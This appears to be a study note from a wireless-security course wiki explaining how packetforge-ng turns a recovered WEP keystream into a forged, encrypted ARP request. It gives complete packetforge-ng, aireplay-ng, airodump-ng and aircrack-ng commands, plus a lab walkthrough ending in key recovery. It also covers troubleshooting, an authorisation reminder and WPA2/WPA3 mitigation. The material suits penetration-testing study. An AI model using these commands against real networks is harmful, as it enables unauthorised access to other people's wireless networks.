# Generating Packets Without Key Knowledge

Part of the [Chop-Chop & Packet Replay Attacks](Readme.md) module. Using a keystream recovered by chopchop or fragmentation, `packetforge-ng` crafts a fully valid, WEP-encrypted packet — most usefully an ARP request — that the access point will accept and replay, all without ever knowing the WEP key.

## Overview

Chopchop ([Chop-Chop-Attack](Chop-Chop-Attack.md)) and fragmentation ([Fragmentation-Attack](Fragmentation-Attack.md)) each recover a **keystream** (`.xor` file) for a single IV, not the WEP key. That keystream is exactly what WEP uses to encrypt a packet: `ciphertext = plaintext XOR keystream`. So if you choose the plaintext, XOR it with the recovered keystream, and prepend the matching IV, you produce a legitimately encrypted frame with a valid ICV — indistinguishable to the AP from a real one. `packetforge-ng` automates this: you supply the keystream and the packet's addressing, and it emits an injectable `.cap`. The forged ARP request is then flooded with aireplay-ng to generate the IV volume that aircrack-ng needs.

- Turns a recovered keystream into a working encrypted packet
- Requires no knowledge of the WEP key
- Default target is a forged ARP request (broadcast)
- Output feeds ARP replay → IV flood → key recovery

---

## Theory

WEP encryption is symmetric and stateless per packet:

```text
encrypted = plaintext XOR RC4(IV || K)
```

The `RC4(IV || K)` term is the keystream. Once chopchop or fragmentation hands you that keystream for a known IV, you can encrypt **any** plaintext up to the keystream's length by XORing:

```text
new_ciphertext = chosen_plaintext XOR recovered_keystream
```

Crucially, WEP's integrity check (the ICV) is a CRC-32 you compute yourself over the chosen plaintext, then encrypt with the same keystream. Because CRC-32 is unkeyed, nothing stops you producing a correct ICV. The AP validates the ICV, sees it pass, and accepts/relays the frame. You have created a valid encrypted packet without the key.

An ARP request is the ideal payload: it is small (fits a short keystream), broadcast (needs no knowledge of live hosts), and provokes the AP to generate a steady stream of new IV-bearing frames when replayed.

---

## How It Works

1. Recover a keystream via chopchop (`aireplay-ng -4`) or fragmentation (`aireplay-ng -5`), producing a `replay_dec-*.xor` file.
2. Decide the packet to forge — typically a broadcast ARP request.
3. `packetforge-ng` builds the chosen plaintext (ARP fields + LLC/SNAP header), computes the ICV, and XORs the whole thing with the keystream.
4. It writes a ready-to-inject `.cap` containing the forged, encrypted frame.
5. Replay the forged packet with `aireplay-ng -2` so the AP re-broadcasts it, each relay minting fresh IVs.
6. airodump-ng captures the IV flood; aircrack-ng recovers the key.

> The forged packet is only as long as the recovered keystream. A short keystream still fits an ARP request, which is why ARP is the go-to payload.

---

## Commands

Forge a broadcast ARP request from a recovered keystream:

```bash
packetforge-ng -0 -a <BSSID> -h <YOUR_MAC> \
  -k 255.255.255.255 -l 255.255.255.255 \
  -y replay_dec-<timestamp>.xor -w forged-arp.cap
```

| Flag | Meaning |
|---|---|
| `-0` | Forge an ARP packet |
| `-a` | AP MAC (BSSID) |
| `-h` | Source MAC — match the associated/fake-auth MAC |
| `-k` | Destination IP (`255.255.255.255` broadcast works) |
| `-l` | Source IP (broadcast works) |
| `-y` | Keystream `.xor` file to encrypt with |
| `-w` | Output file for the forged packet |

Replay the forged packet and collect the resulting IVs:

```bash
aireplay-ng -2 -r forged-arp.cap wlan0mon
airodump-ng --channel <CH> --bssid <BSSID> --write <prefix> wlan0mon
aircrack-ng <prefix>-01.cap
```

Inspect a forged packet before injecting (optional):

```bash
tcpdump -r forged-arp.cap -e -n
```

---

## Example / Lab Walkthrough

Assume chopchop produced `replay_dec-0916-114343.xor` against `AP 50:D4:F7:47:82:46`, attacker MAC `58:A0:23:DD:A3:10`.

Forge the ARP:

```bash
packetforge-ng -0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 \
  -k 255.255.255.255 -l 255.255.255.255 \
  -y replay_dec-0916-114343.xor -w /tmp/arp.cap
```

Expected output:

```text
Wrote packet to: /tmp/arp.cap
```

Associate (if not already), replay the forged ARP, and collect IVs:

```bash
aireplay-ng -1 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
aireplay-ng -2 -r /tmp/arp.cap wlan0mon
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/wep wlan0mon
```

`aireplay-ng -2` will prompt to use the packet; accept with `y` and watch `#Data` climb. Once past the PTW threshold:

```bash
aircrack-ng /tmp/wep-01.cap
```

```text
KEY FOUND! [ 1A:2B:3C:4D:5E ]
```

---

## Best Practices

- Keep the source MAC (`-h`) identical across fake-auth, keystream recovery, and packetforge-ng — a mismatch silently fails.
- Fake-authenticate (`aireplay-ng -1`) before replaying; the AP ignores frames from an unassociated MAC.
- Use broadcast IPs (`255.255.255.255`) so the forged ARP needs no knowledge of real hosts.
- A longer recovered keystream lets you forge larger packets; ARP needs only a short one.
- Verify the forged frame with `tcpdump`/`tshark` before flooding if injection is not producing IVs.

---

## Security Considerations

- This technique proves that a recovered keystream is as dangerous as the key itself for injection purposes — WEP's unkeyed CRC-32 ICV lets anyone forge valid frames.
- Replaying the forged ARP is loud: a continuous injection stream is obvious to a WIDS.
- Only forge and inject against networks you are explicitly authorised to test.
- Mitigation is protocol replacement: WPA2-AES (CCMP) and WPA3 use keyed integrity (MIC), so forged frames are rejected.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `packetforge-ng` errors on keystream | Wrong/empty `.xor` file | Re-run chopchop/fragmentation |
| Forged ARP not accepted on replay | Wrong `-h` MAC | Match the associated MAC exactly |
| `#Data` not increasing after replay | Not associated with AP | Run `aireplay-ng -1` fake auth first |
| Keystream too short to forge ARP | Source packet too small | Recover from a larger captured frame |
| Injection works but no IVs captured | Wrong channel/BSSID in airodump | Re-lock `--channel` and `--bssid` |

---

## References

- Aircrack-ng packetforge-ng docs: https://www.aircrack-ng.org/doku.php?id=packetforge-ng
- Aircrack-ng aireplay-ng docs: https://www.aircrack-ng.org/doku.php?id=aireplay-ng
- Aircrack-ng fragmentation tutorial: https://www.aircrack-ng.org/doku.php?id=fragmentation

---

## Related
- [Chop-Chop-Attack](Chop-Chop-Attack.md) — recovers the keystream this note reuses
- [Fragmentation-Attack](Fragmentation-Attack.md) — alternative keystream source
- [Keystream-Reuse-Exploitation](../WEP-Cracking-Techniques/Keystream-Reuse-Exploitation.md) — why a keystream can encrypt new packets
- [ARP-Request-Replay-Attack](ARP-Request-Replay-Attack.md) — floods IVs using the forged ARP
- [Aireplay-ng](../WEP-Cracking-Techniques/Aireplay-ng.md) — provides fake-auth and interactive replay modes
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — recovers the key from the resulting IV flood
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — parent WEP attack workflow
- [WEP-Encryption-Mechanism](../Wireless-Encryption-and-Authentication/WEP-Encryption-Mechanism.md) — the unkeyed ICV that makes forgery possible
- [Chop-Chop & Packet Replay Attacks](Readme.md) — parent module index
